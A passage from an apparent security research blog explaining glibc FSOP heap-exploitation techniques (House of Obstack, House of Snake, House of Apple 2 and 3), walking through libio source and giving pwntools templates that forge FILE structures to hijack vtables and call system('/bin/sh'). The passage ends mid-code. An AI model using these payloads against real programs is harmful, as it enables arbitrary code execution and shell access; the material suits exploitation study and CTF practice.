	 _obstack_newchunk (__o, __len);				      \
       memcpy (__o->next_free, where, __len);				      \
       __o->next_free += __len;						      \
       (void) 0; })


```

Similarly to House of Lys, this ends up calling `_obstack_newchunk`. 

This function needs to move n bytes from the data into the buffer into `_IO_write` obstack buffer. First, it checks if we have n bytes of space to write into available. If not, we need to extend the obstack by n bytes before reading into it.

The only difference to the exploit is the conditions we need to meet.

- `fp->_IO_write_ptr + n > fp->_IO_write_end`

- `__o->next_free + n > __o->chunk_limit`

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_mode = 192
	vtable = 0xd8
	obstack = 0xe0 
	
class obstack:
    chunkfun       = 56
    extra_arg      = 56+16
    use_extra_arg  = 56+16+8

fake_stderr = flat({
	#we can't control n so just make sure it enters the if
	File._IO_write_ptr: 0xdeadbeef,
	File._lock: heap+0x10, #lock
	File.vtable : libc.sym._IO_obstack_jumps,#vtable
	File.obstack: stderr + 0xe8 - obstack.chunkfun, #obstack
	0xe8: libc.sym.system, #obstack.chunkfun
	0xe8 + (obstack.extra_arg - obstack.chunkfun): next(libc.search(b'/bin/sh\x00')),#obstack.extraarg
	0xe8 + (obstack.use_extra_arg- obstack.chunkfun): 1, #obstack.useextraarg
	
}, filler = b'\x00', word_size=64)

```

---

This entire _IO_jump_t vtable was removed in 2.37, rendering this obsolete.

## 2.44

### House of Snake

Remember when I said House of Obstack died in 2.37? Well, I lied, kind of.

Since I'm writing this, you can probably guess that obstack found a way to survive past the vtable removal. The obstack struct still remains in memory!  [Here is the original article covering this method](https://www.cnblogs.com/7resp4ss/p/17300224.html#house_of_snake%E4%B8%80%E6%9D%A1%E9%AB%98%E7%89%88%E6%9C%ACglibc-io%E8%B0%83%E7%94%A8%E9%93%BE).

#### _IO_printf_buffer_as_file_jumps

The vtable we're going to be focusing on is `_IO_printf_buffer_as_file_jumps`:

```c
[IO_PRINTF_BUFFER_AS_FILE_JUMPS] = {
    JUMP_INIT_DUMMY,
    JUMP_INIT (finish, NULL),
    JUMP_INIT (overflow, __printf_buffer_as_file_overflow),
    JUMP_INIT (underflow, NULL),
    JUMP_INIT (uflow, NULL),
    JUMP_INIT (pbackfail, NULL),
    JUMP_INIT (xsputn, __printf_buffer_as_file_xsputn),
    JUMP_INIT (xsgetn, NULL),
    JUMP_INIT (seekoff, NULL),
    JUMP_INIT (seekpos, NULL),
    JUMP_INIT (setbuf, NULL),
    JUMP_INIT (sync, NULL),
    JUMP_INIT (doallocate, NULL),
    JUMP_INIT (read, NULL),
    JUMP_INIT (write, NULL),
    JUMP_INIT (seek, NULL),
    JUMP_INIT (close, NULL),
    JUMP_INIT (stat, NULL),
    JUMP_INIT (showmanyc, NULL),
    JUMP_INIT (imbue, NULL)
  },
```

This is yet another thing that exists solely because of backwards compatibility.

A couple of things happened in 2.37, when `_IO_obstack_jumps` was removed. 

Up until this version of libc, `vfprintf` was built on top of FILE. Meaning `snprintf`, `vsprintf` and all their cousins needed to wrap all strings in fake FILEs. But Florian Weimer rewrote this system, decoupling `printf` from `libio`. Instead of an entire fat FILE, `printf` variants (that work with strings in memory) only need a `__printf_buffer` struct:

```c
struct __printf_buffer
{
  /* These pointer members follow FILE streams.  write_ptr and
     write_end must be initialized to cover the target buffer.  See
     __printf_buffer_init.

     Data can be written directly to *write_ptr while write_ptr !=
     write_end, and write_ptr can be advanced accordingly.  Note that
     is not possible to use the apparently-unused part of the buffer
     as scratch space because sprintf (and snprintf, but that is a bit
     iffy) must only write the minimum number of characters produced
     by the format string and its arguments.

     write_base must be initialized to be equal to write_ptr.  The
     framework uses this pointer to compute the total number of
     written bytes, together with the written field.  See
     __printf_buffer_done.

     write_base and write_end are only read by the generic functions
     after initialization, only the flush implementation called from
     __printf_buffer_flush might change these pointers.  See the
     comment on Xprintf (buffer_do_flush) in Xprintf_buffer_flush.c
     for details regarding the flush operation.  */
  char *write_base;
  char *write_ptr;
  char *write_end;

  /* Number of characters written so far (excluding the current
     buffer).  Potentially updated on flush.  The actual number of
     written bytes also includes the unflushed-but-written buffer
     part, write_ptr - write_base.  A 64-bit value is used to avoid
     the need for overflow checks.  */
  uint64_t written;

  /* Identifies the flush callback.  */
  enum __printf_buffer_mode mode;
};

enum __printf_buffer_mode
  {
    __printf_buffer_mode_failed,
    __printf_buffer_mode_sprintf,
    __printf_buffer_mode_snprintf,
    __printf_buffer_mode_sprintf_chk,
    __printf_buffer_mode_to_file,
    __printf_buffer_mode_asprintf,
    __printf_buffer_mode_dprintf,
    __printf_buffer_mode_strfmon,
    __printf_buffer_mode_fp,         /* For __printf_fp_l_buffer.  */
    __printf_buffer_mode_fp_to_wide, /* For __wprintf_fp_l_buffer.  */
    __printf_buffer_mode_fphex_to_wide, /* For __wprintf_fphex_l_buffer.  */
    __printf_buffer_mode_obstack,    /* For __printf_buffer_flush_obstack.  */
  };
  
```

All these different types of files were converted into modes.

HOWEVER. `printf` with custom format specifiers still require a FILE object, because the ABI says so. By that I mean that you can set up your own custom format specifiers with `register_printf_specifier`. You probably didn't know about this, because nobody uses this feature, but it exists.

That's why this file stucture came into existance: 

```c
struct __printf_buffer_as_file
{
  /* Interface to libio.  */
  FILE stream;
  const struct _IO_jump_t *vtable;

  /* Pointer to the underlying buffer.  */
  struct __printf_buffer *next;
};
```

The struct just stuck the `__printf_buffer` struct on top of a normal `_IO_FILE_plus`.

This is the structure actually using the `_IO_printf_buffer_as_file_jumps` vtable.

#### __printf_buffer_as_file_overflow

Let's look at the overflow slot here:

```c
int
__printf_buffer_as_file_overflow (FILE *fp, int ch)
{
  struct __printf_buffer_as_file *file = (struct __printf_buffer_as_file *) fp;

  __printf_buffer_as_file_commit (file);

  /* EOF means only a flush is requested.   */
  if (ch != EOF)
    __printf_buffer_putc (file->next, ch);

  /* Ensure that flushing actually produces room.  */
  if (!__printf_buffer_has_failed (file->next)
      && file->next->write_ptr == file->next->write_end)
    __printf_buffer_flush (file->next);

  __printf_buffer_as_file_switch_to_buffer (file);

  if (!__printf_buffer_has_failed (file->next))
    return (unsigned char) ch;
  else
    return EOF;
}
```

First, `__printf_buffer_as_file_commit` checks whether the file is consistent with the underlying `__printf_buffer`:

```c
/* Commit the data directly written through the stdio stream.  */
static void
__printf_buffer_as_file_commit (struct __printf_buffer_as_file *file)
{
  /* Check that the write pointers in the file stream are consistent
     with the next buffer.  */
  assert (file->stream._IO_write_ptr >= file->next->write_ptr);
  assert (file->stream._IO_write_ptr <= file->next->write_end);
  assert (file->stream._IO_write_base == file->next->write_base);
  assert (file->stream._IO_write_end == file->next->write_end);

  file->next->write_ptr = file->stream._IO_write_ptr;
}
```

Let's move into `__printf_buffer_flush`. This function isn't defined anywhere, but I found `__printf_buffer_do_flush` at `stdio-common/printf_buffer_flush.c`. My best guess is that it's a macro or something?

```c
static void
__printf_buffer_do_flush (struct __printf_buffer *buf)
{
  switch (buf->mode)
    {
    case __printf_buffer_mode_failed:
    case __printf_buffer_mode_sprintf:
      return;
    case __printf_buffer_mode_snprintf:
      __printf_buffer_flush_snprintf ((struct __printf_buffer_snprintf *) buf);
      return;
    // ...
    // a bunch of other checks happen, one for every mode. 
    //but we only care about this:
    case __printf_buffer_mode_obstack:
      __printf_buffer_flush_obstack ((struct __printf_buffer_obstack *) buf);
      return;
    }
  __builtin_trap ();
}
```

You can see this last case casts our `__printf_buffer` to a `__printf_buffer_obstack`:

```c
struct __printf_buffer_obstack
{
  struct __printf_buffer base;
  struct obstack *obstack;

  /* obstack_1grow is called for compatibility reasons.  This needs
     one extra character, and this is the backing store for it.  */
  char ch;
};

```

This is just sticking an obstack struct on top of the `__printf_buffer`. It also appends a char field, `ch`. 

The function called with our `__printf_buffer_obstack` is `__printf_buffer_flush_obstack`.

```c
void
__printf_buffer_flush_obstack (struct __printf_buffer_obstack *buf)
{
  /* About to switch buffers, so record the bytes written so far.  */
  buf->base.written += buf->base.write_ptr - buf->base.write_base;

  if (buf->base.write_ptr == &buf->ch + 1)
    {
      /* Errors are reported via a callback mechanism (presumably for
	 process termination).  */
      obstack_1grow (buf->obstack, buf->ch);
      buf->base.write_base = obstack_next_free (buf->obstack);
      buf->base.write_ptr = buf->base.write_base;
      size_t size = obstack_room (buf->obstack);
      buf->base.write_end = buf->base.write_ptr + size;
      /* Reserve the space on the obstack size.  */
      obstack_blank_fast (buf->obstack, size);
    }
  else
    {
      /* Obtain the extra character.  */
      buf->base.write_base = &buf->ch;
      buf->base.write_ptr = &buf->ch;
      buf->base.write_end = &buf->ch + 1;
    }
}
```

And if it isn't our friend `obstack_1grow`! Do you remember him from [`_IO_obstack_overflow`](/writeup-blog/research/fsop/#_io_obstack_overflow)?

I'll paste the functions here as well. For a better explaination you can just read the first section they appear in.

```c
# define obstack_1grow(OBSTACK, datum)					      \
  __extension__								      \
    ({ struct obstack *__o = (OBSTACK);					      \
       if (__o->next_free + 1 > __o->chunk_limit)			      \
	 _obstack_newchunk (__o, 1);					      \
       obstack_1grow_fast (__o, datum);					      \
       (void) 0; })
       
# define CALL_CHUNKFUN(h, size) \
  (((h)->use_extra_arg)							      \
   ? (*(h)->chunkfun)((h)->extra_arg, (size))				      \
   : (*(struct _obstack_chunk *(*)(long))(h)->chunkfun)((size)))
   
void
_obstack_newchunk (struct obstack *h, int length)
{
  struct _obstack_chunk *old_chunk = h->chunk;
  struct _obstack_chunk *new_chunk;
  long new_size;
  long obj_size = h->next_free - h->object_base;
  long i;
  long already;
  char *object_base;

  /* Compute size for new chunk.  */
  new_size = (obj_size + length) + (obj_size >> 3) + h->alignment_mask + 100;
  if (new_size < h->chunk_size)
    new_size = h->chunk_size;

  /* Allocate and initialize the new chunk.  */
  new_chunk = CALL_CHUNKFUN (h, new_size);
  
...
```

So we've reached the end of this codepath. There's quite a few conditions we need to meet, though. 

- `file->stream._IO_write_ptr >= file->next->write_ptr`

- `file->stream._IO_write_ptr <= file->next->write_end`

- `file->stream._IO_write_base == file->next->write_base`

- `file->stream._IO_write_end == file->next->write_end`

And the FILE's `write_ptr` will get loaded into the `__printf_buffer`'s.

- `__printf_buffer_obstack->base.write_ptr == &__printf_buffer_obstack->ch + 1`

- `__printf_buffer_mode` == `__printf_buffer_mode_obstack` == 11

The rest are the same as the original House of Obstack. Only this time we do have to overwrite `_IO_list_all` and trigger the exploit through exit's overflow.

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_lock = 136
	_offset = 144
	_mode = 192
	vtable = 0xd8
	_next = 0xe0 #next is a __printf_buffer struct
	
class obstack:
	chunkfun = 56
	extra_arg = 72
	use_extra_arg = 80
	
class __printf_buffer_obstack:
	write_base = 0
	write_ptr = 8
	write_end = 16
	mode = 32
	obstack = 40
	ch = 48

class File_offset:
	def __init__(self, base=0):
		self.base = base
	def __getattr__(self, name):
		return getattr(File, name) + self.base
		
f = File_offset(-0x10)

_IO_printf_buffer_as_file_jumps = libc.address + 0x1d6900
fake_file_addr = heap + 0x710

fake_file = flat({
	#write ptr for __printf_buffer = addr of ch + 1
	f._IO_write_ptr: fake_file_addr + 0xf0 + __printf_buffer_obstack.ch + 1,
	#write end needs to be same for __printf_buffer and FILE
	f._IO_write_end: fake_file_addr + 0xf0 + __printf_buffer_obstack.ch + 1,
	f._lock: heap+0x10,
	f.vtable: _IO_printf_buffer_as_file_jumps,
	f._next: fake_file_addr + 0xf0,
	#__printf_buffer_obstack 
	0xf0: {
		#write_ptr <= write_end
		__printf_buffer_obstack.write_end: fake_file_addr + 0xf0 + __printf_buffer_obstack.ch + 1,
		__printf_buffer_obstack.mode: 11,
		__printf_buffer_obstack.obstack: fake_file_addr + 0x130,
	},
	0x130: {
		obstack.chunkfun: libc.sym.system,
		obstack.extra_arg: next(libc.search(b'/bin/sh\x00')),
		obstack.use_extra_arg: 1,
		},	
}, filler = b'\x00', word_size=64)

```

---

Since House of Apple is one of the more commonly used set of exploits, I'll try to be as thorough as possible with my explanations.

### House of Apple 2 

I suggest taking a look at [_wide_data](/writeup-blog/research/fsop/#_wide_data) again. Here, we're going to leverage the `_IO_wfile_jumps` through a couple of different code paths.

#### _IO_wfile_overflow

The House of Apple 2 exploit can be achieved through `_IO_wfile_overflow`.

Normally `fwrite` will call the `_IO_wfile_xsputn` from the `__xsputn` vtable slot. But we can shift the vtable, like we did for [`_IO_str_finish`](/writeup-blog/research/fsop/#_io_str_finish), and get it to land on `_IO_wfile_overflow` (offset by `-0x20`).

What's more, `__malloc_assert` (or any function that performs formatted output) calls `__vfprintf_internal` which uses the `process_string_arg` macro:

```c
# define process_string_arg()						      \
    LABEL (form_character):						      \
      /* Character.  */							      \
      if (is_long)							      \
	goto LABEL (form_wcharacter);					      \
      --width;	/* Account for the character itself.  */		      \
      if (!left)							      \
	PAD (L' ');							      \
      outchar (__btowc ((unsigned char) process_arg_int ())); /* Promoted. */ \
      if (left)								      \
	PAD (L' ');							      \
      break;		
      
...

#define PAD(Padchar)							\
  do									\
    {									\
      done = pad_func (s, (Padchar), width, done);			\
      if (done < 0)							\
	goto all_done;							\
    }									\
  while (0)
...

pad_func (FILE *s, CHAR_T padchar, int width, int done)
{
  if (width > 0)
    {
      ssize_t written;
#ifndef COMPILE_WPRINTF
      written = _IO_padn (s, padchar, width);
#else
      written = _IO_wpadn (s, padchar, width);
#endif

...

_IO_wpadn (FILE *fp, wint_t pad, ssize_t count)
{
  wchar_t padbuf[PADSIZE];
  const wchar_t *padptr;
  int i;
  size_t written = 0;
  size_t w;

  if (pad == L' ')
    padptr = blanks;
  else if (pad == L'0')
    padptr = zeroes;
  else
    {
      for (i = PADSIZE; --i >= 0; )
	padbuf[i] = pad;
      padptr = padbuf;
    }
  for (i = count; i >= PADSIZE; i -= PADSIZE)
    {
      w = _IO_sputn (fp, (char *) padptr, PADSIZE); //_IO_sputn is called
      
...

#define _IO_sputn(__fp, __s, __n) _IO_XSPUTN (__fp, __s, __n)
       
```

The `__malloc_assert` path is known as House of Kiwi (which was patched in 2.36, and then the function got completely removed in 2.37, as I previously mentioned). In my opinion, it can be considered a House of Apple 2 variant. That's why I didn't include a separate section for it.

(Or, some code paths lead to the `__overflow` slot getting called on its own, with no need to offset anything.

Like, for example, `_IO_cleanup`'s flushing mechanism at `exit`. This specific trigger was used by the *original* House of Apple 1.)

The vtables in which `_IO_wdefault_xsputn` appears are:

- `_IO_wstrn_jumps`

- `_IO_wmem_jumps`

- `_IO_wstr_jumps`

- `_IO_helper_jumps`

And also the vtable function `_IO_wfile_xsputn` from:

- `_IO_wfile_jumps_mmap` 

- `_IO_wfile_jumps_maybe_mmap`

- `_IO_wfile_jumps`

calls `_IO_wdefault_xsputn`:

```c
_IO_wfile_xsputn (FILE *f, const void *data, size_t n)
{
  const wchar_t *s = (const wchar_t *) data;
  size_t to_do = n;
  int must_flush = 0;
  size_t count;

  if (n <= 0)
    return 0;

  /* First figure out how much space is available in the buffer. */
  count = f->_wide_data->_IO_write_end - f->_wide_data->_IO_write_ptr;
  if ((f->_flags & _IO_LINE_BUF) && (f->_flags & _IO_CURRENTLY_PUTTING))
    {
      count = f->_wide_data->_IO_buf_end - f->_wide_data->_IO_write_ptr;
      if (count >= n)
        ...
    }
  /* Then fill the buffer. */
  if (count > 0)
    {
      if (count > to_do)
	count = to_do;
      if (count > 20)
	{
	  f->_wide_data->_IO_write_ptr =
	    __wmempcpy (f->_wide_data->_IO_write_ptr, s, count);
	  s += count;
	}
     ...
      to_do -= count;
    }
  if (to_do > 0)
    to_do -= _IO_wdefault_xsputn (f, s, to_do);
}
```

In any case, `_IO_wdefault_xsputn` eventually calls `__woverflow` itself, anyways:

```c
_IO_wdefault_xsputn (FILE *f, const void *data, size_t n)
{
  const wchar_t *s = (const wchar_t *) data;
  size_t more = n;
  if (more <= 0)
    return 0;
  for (;;)
    {
      /* Space available. */
      ssize_t count = (f->_wide_data->_IO_write_end
                       - f->_wide_data->_IO_write_ptr);
      if (count > 0)
	{
	  if ((size_t) count > more)
	    count = more;
	  if (count > 20)
	    {
	      f->_wide_data->_IO_write_ptr =
		__wmempcpy (f->_wide_data->_IO_write_ptr, s, count);
	      s += count;
            }
	  else if (count <= 0)
	    count = 0;
	  else
	    {
	      wchar_t *p = f->_wide_data->_IO_write_ptr;
	      ssize_t i;
	      for (i = count; --i >= 0; )
		*p++ = *s++;
	      f->_wide_data->_IO_write_ptr = p;
            }
	  more -= count;
        }
      if (more == 0 || __woverflow (f, *s++) == WEOF) // HERE !!
	break;
      more--;
    }
  return n - more;
}
libc_hidden_def (_IO_wdefault_xsputn)
```

You *should* shift the vtable to jump straight to `__woverflow`, but because it ends up getting called anyways, it's not exactly necessary. 

Let's take a look at the `__woverflow` slot:

```c
wint_t
_IO_wfile_overflow (_IO_FILE *f, wint_t wch)
{
  if (f->_flags & _IO_NO_WRITES) /* SET ERROR */
    {
      f->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return WEOF;
    }
  /* If currently reading or no buffer allocated. */
  if ((f->_flags & _IO_CURRENTLY_PUTTING) == 0)
    {
      /* Allocate a buffer if needed. */
      if (f->_wide_data->_IO_write_base == 0)
	{
	  _IO_wdoallocbuf (f);
	  _IO_wsetg (f, f->_wide_data->_IO_buf_base,
		     f->_wide_data->_IO_buf_base, f->_wide_data->_IO_buf_base);

	  if (f->_IO_write_base == NULL)
	    {
	      _IO_doallocbuf (f);
	      _IO_setg (f, f->_IO_buf_base, f->_IO_buf_base, f->_IO_buf_base);
	    }
	}
      else
	{
	  /* Otherwise must be currently reading.  If _IO_read_ptr
	     (and hence also _IO_read_end) is at the buffer end,
	     logically slide the buffer forwards one block (by setting
	     the read pointers to all point at the beginning of the
	     block).  This makes room for subsequent output.
	     Otherwise, set the read pointers to _IO_read_end (leaving
	     that alone, so it can continue to correspond to the
	     external position). */
	  ...
  }
  }
}
```

What interests us here is `_IO_wdoallocbuf`.

```c
void
_IO_wdoallocbuf (_IO_FILE *fp)
{
  if (fp->_wide_data->_IO_buf_base)
    return;
  if (!(fp->_flags & _IO_UNBUFFERED))
    if ((wint_t)_IO_WDOALLOCATE (fp) != WEOF)
      return;
  _IO_wsetb (fp, fp->_wide_data->_shortbuf,
		     fp->_wide_data->_shortbuf + 1, 0);
}
libc_hidden_def (_IO_wdoallocbuf)
```

```c
#define _IO_DOALLOCATE(FP) JUMP0 (__doallocate, FP)
#define _IO_WDOALLOCATE(FP) WJUMP0 (__doallocate, FP)

```

So this `_IO_WDOALLOCATE` will just jump to the `__doallocate` slot in the wide vtable.

(You can see its evil twin macro above, doing the vtable verification for a regular FILE...)

But all of the checks are done on the `_wide_data` structure, and the function `__doallocate` is the one from the `_wide_data` vtable as well.

The checks we need to satisfy are:

- `fp->_wide_data->_IO_buf_base == 0`

- `!(fp->_flags & _IO_UNBUFFERED)` (2)

- `!f->_flags & _IO_NO_WRITES` (8)

- `!(f->_flags & _IO_CURRENTLY_PUTTING)` (0x800)

- `f->_wide_data->_IO_write_base == 0`

Just nulling the `flags` solves most of these, but we need our `_wide_data`'s `_IO_write_base` and `_IO_buf_base` to be NULL.

The final chain is:

- `malloc_assert`/`_IO_flush_all_lockp`/`fwrite`/`vfprintf`

  - `_IO_wfile_overflow`
  
    - `_IO_wdoallocbuf`
    
      - `_IO_WDOALLOCATE`
      
        - `*(fp->_wide_data->_wide_vtable + 0x68)(fp)`

So let's see how thigs should look.

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	
class _IO_wide_data:
    _IO_read_ptr = 0
    _IO_read_end = 8
    _IO_read_base = 16
    _IO_write_base = 24
    _IO_write_ptr = 32
    _IO_write_end = 40
    _IO_buf_base = 48
    _IO_buf_end = 56
    _IO_codecvt = 104
    _wide_vtable = 224
	
fake_file = flat({
	File._lock: heap, # always needs to point to *address = NULL
	File._mode: 0xffffffff,
	File._wide_data: fake_file_addr + 0xe0,
	File.vtable: libc.sym._IO_wfile_jumps - 0x20,
	#_wide_data's _IO_write_base/buf_base are going to get nulled
	0xe0 + _IO_wide_data._wide_vtable: fake_file_addr + 0xe8 - 104, 
	#104 is __doallocate's offset
	0xe8: system
}, filler = b'\x00', word_size=64)

```

Once again, this payload can definitely be optimised, this is just for the sake of understanding the logic behind it.

When jumping into the fake `__doallocate`, both `rdi` and `rdx` will point to the beginning of the fake file structure, so we can leverage this through `setcontext` gadgets.

#### _IO_wdefault_xsgetn

We've seen the `_IO_wdefault_xsputn` but the `_IO_wdefault_xsgetn` is just as exploitable.

This is reachable through a function like `fread`, and actually calling the `xsgetn` slot, or by shifting the vtable.

This function is part of the following vtables:

- `_IO_wmem_jumps`

- `_IO_wstr_jumps`

- `_IO_helper_jumps`

To trigger it you might need to adjust the offset of the vtable.

```c
#define _IO_in_put_mode(_fp) ((_fp)->_flags & _IO_CURRENTLY_PUTTING)

size_t
_IO_wdefault_xsgetn (FILE *fp, void *data, size_t n)
{
  size_t more = n;
  wchar_t *s = (wchar_t*) data;
  for (;;)
    {
      /* Data available. */
      ssize_t count = (fp->_wide_data->_IO_read_end
                       - fp->_wide_data->_IO_read_ptr);
      if (count > 0)
	{
	  if ((size_t) count > more)
	    count = more;
	  if (count > 20)
	    {
	      s = __wmempcpy (s, fp->_wide_data->_IO_read_ptr, count);
	      fp->_wide_data->_IO_read_ptr += count;
	    }
	  else if (count <= 0)
	    count = 0;
	  else
	    {
	      wchar_t *p = fp->_wide_data->_IO_read_ptr;
	      int i = (int) count;
	      while (--i >= 0)
		*s++ = *p++;
	      fp->_wide_data->_IO_read_ptr = p;
            }
            more -= count;
        }
      if (more == 0 || __wunderflow (fp) == WEOF)
	break;
    }
  return n - more;
}
libc_hidden_def (_IO_wdefault_xsgetn)

...

wint_t
__wunderflow (FILE *fp)
{
  if (fp->_mode < 0 || (fp->_mode == 0 && _IO_fwide (fp, 1) != 1))
    return WEOF;

  if (fp->_mode == 0)
    _IO_fwide (fp, 1);
  if (_IO_in_put_mode (fp))
    if (_IO_switch_to_wget_mode (fp) == EOF)
      ....
  return _IO_UNDERFLOW (fp);
}
libc_hidden_def (__wunderflow)

...

//is there anything in the buffer to flush?
int
_IO_switch_to_wget_mode (FILE *fp)
{
  if (fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base)
    if ((wint_t)_IO_WOVERFLOW (fp, WEOF) == WEOF)
      return EOF;
```

The function getting called here is `__wunderflow`, which will eventually trigger the `_IO_UNDERFLOW` macro. But before we even reach that point in the function, `_IO_switch_to_wget_mode` is going to do `_IO_WOVERFLOW` from the wide vtable for us. 

Now that that's settled, let's also look at the conditions we need to meet.

- `n` = `more` = `rdx` from `_IO_wdefault_xsgetn` isn't null 

  - `if (more == 0 || __wunderflow (fp) == WEOF)` evaluates before calling `__wunderflow`

- `fp->_mode > 0`

- `fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base`

- `(_fp)->_flags & _IO_CURRENTLY_PUTTING != 0` (0x800)

That's it, after this it does a similar thing to the exploit above, except jumping to the `__overflow` slot from the `_wide_data` vtable (at offset `0x18`).

The final chain is:

- `fread`/`vfscanf`/shift vtable

  - `_IO_wdefault_xsgetn`
  
    - `__wunderflow`
    
      - `_IO_switch_to_wget_mode`
      
        - `_IO_WOVERFLOW`
      
          - `*(fp->_wide_data->_wide_vtable + 0x18)(fp)`

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	
class _IO_wide_data:
    _IO_read_ptr = 0
    _IO_read_end = 8
    _IO_read_base = 16
    _IO_write_base = 24
    _IO_write_ptr = 32
    _IO_write_end = 40
    _IO_buf_base = 48
    _IO_buf_end = 56
    _IO_codecvt = 104
    _wide_vtable = 224
	
fake_file = flat({
    File._flags: 0x800,
	File._lock: heap, # always needs to point to *address = NULL
	File._mode: 1,
	File._wide_data: fake_file_addr + 0xe0,
	File.vtable: libc.sym._IO_wstr_jumps+8, # adjust offset as needed
	0xe0 + _IO_wide_data._IO_write_ptr: 1,
	0xe0 + _IO_wide_data._wide_vtable: fake_file_addr + 0x100 - 0x18, 
	#0x100 to not overwrite other _wide_data fields
	#0x18 is __overflow's offset
	0x100: system
}, filler = b'\x00', word_size=64)

```

#### _IO_wfile_underflow_mmap

This is also considered part of the House of Apple 2 exploit.

I talked a little about these jump tables [earlier](/writeup-blog/research/fsop/#maybe_mmap).

Looking at the function:

```c
wint_t
_IO_wfile_underflow_mmap (FILE *fp)
{
  struct _IO_codecvt *cd;
  const char *read_stop;

  if (__glibc_unlikely (fp->_flags & _IO_NO_READS))
    {
      fp->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return WEOF;
    }
  if (fp->_wide_data->_IO_read_ptr < fp->_wide_data->_IO_read_end)
    return *fp->_wide_data->_IO_read_ptr;

  cd = fp->_codecvt;

  /* Maybe there is something left in the external buffer.  */
  if (fp->_IO_read_ptr >= fp->_IO_read_end
      /* No.  But maybe the read buffer is not fully set up.  */
      && _IO_file_underflow_mmap (fp) == EOF)
    /* Nothing available.  _IO_file_underflow_mmap has set the EOF or error
       flags as appropriate.  */
    return WEOF;

  /* There is more in the external.  Convert it.  */
  read_stop = (const char *) fp->_IO_read_ptr;

  if (fp->_wide_data->_IO_buf_base == NULL)
    {
      /* Maybe we already have a push back pointer.  */
      if (fp->_wide_data->_IO_save_base != NULL)
	{
	  free (fp->_wide_data->_IO_save_base);
	  fp->_flags &= ~_IO_IN_BACKUP;
	}
      _IO_wdoallocbuf (fp); // HEEERE
    }

  ...
```

`_IO_wdoallocbuf` ends up getting called, nice, so just like the [`_IO_wfile_overflow`](/writeup-blog/research/fsop/#_io_wfile_overflow) function!

We need:

- `fp->_wide_data->_IO_read_ptr >= fp->_wide_data->_IO_read_end`

- `fp->_IO_read_ptr < fp->_IO_read_end`

- `fp->_wide_data->_IO_buf_base == NULL`

- `fp->_wide_data->_IO_save_base == NULL`

- `!(fp->_flags & _IO_UNBUFFERED)` (0x2)

`flags` can be null, but if it needs to be a valid system argument, you can pass it ` sh` (with a space as first byte).

The final chain is:

- shift vtable

  - `_IO_wfile_underflow_mmap`
  
    - `_IO_wdoallocbuf`
    
      - `_IO_WDOALLOCATE`
            
        - `*(fp->_wide_data->_wide_vtable + 0x68)(fp)`

#### Template

```python
class File:
	flags = 0x0
	_IO_read_ptr = 8
	_IO_read_end = 16
	_IO_read_base = 24
	_IO_write_base = 32
	_IO_write_ptr = 40
	_IO_write_end = 48
	_IO_buf_base = 56
	_IO_buf_end = 64
	_chain = 104
	_fileno = 112
	_lock = 136
	_offset = 144
	_wide_data = 160
	_mode = 192
	vtable = 0xd8
	
class _IO_wide_data:
    _IO_read_ptr = 0
    _IO_read_end = 8
    _IO_read_base = 16
    _IO_write_base = 24
    _IO_write_ptr = 32
    _IO_write_end = 40
    _IO_buf_base = 48
    _IO_buf_end = 56
    _IO_codecvt = 104
    _wide_vtable = 224
	
fake_file = flat({
    File._flags: ' sh',
    File._IO_read_end: 1,
	File._lock: heap, # always needs to point to *address = NULL
	File._mode: 0xffffffff,
	File._wide_data: fake_file_addr + 0xe0,
	File.vtable: libc.sym._IO_wfile_jumps_mmap- 0x18, # adjust offset as needed
	0xe0 + _IO_wide_data._wide_vtable: fake_file_addr + 0x100 - 0x68, 
	#0x68 is __overflow's offset
	0x100: system
}, filler = b'\x00', word_size=64)

```

### House of Apple 3

I suggest [looking at the codecvt structure again](/writeup-blog/research/fsop/#_codecvt). 

#### _IO_wfile_underflow -> __libio_codecvt_in

This technique relies on the `_IO_wfile_underflow` function (only in `_IO_wfile_jumps`), and on the `__libio_codecvt_in` function. 

Here is our function:

```c
wint_t
_IO_wfile_underflow (FILE *fp)
{
  struct _IO_codecvt *cd;
  enum __codecvt_result status;
  ssize_t count;

  /* C99 requires EOF to be "sticky".  */
  if (fp->_flags & _IO_EOF_SEEN)
    return WEOF;

  if (__glibc_unlikely (fp->_flags & _IO_NO_READS))
    {
      fp->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return WEOF;
    }
  if (fp->_wide_data->_IO_read_ptr < fp->_wide_data->_IO_read_end)
    return *fp->_wide_data->_IO_read_ptr;

  cd = fp->_codecvt; // gets passed as arg

  /* Maybe there is something left in the external buffer.  */
  if (fp->_IO_read_ptr < fp->_IO_read_end)
    {
      /* There is more in the external.  Convert it.  */
      const char *read_stop = (const char *) fp->_IO_read_ptr;

      fp->_wide_data->_IO_last_state = fp->_wide_data->_IO_state;
      fp->_wide_data->_IO_read_base = fp->_wide_data->_IO_read_ptr =
	fp->_wide_data->_IO_buf_base;
      status = __libio_codecvt_in (cd, &fp->_wide_data->_IO_state,
				   fp->_IO_read_ptr, fp->_IO_read_end, // start; normal bytes
				   &read_stop,
				   fp->_wide_data->_IO_read_ptr, 
				   fp->_wide_data->_IO_buf_end, // end.
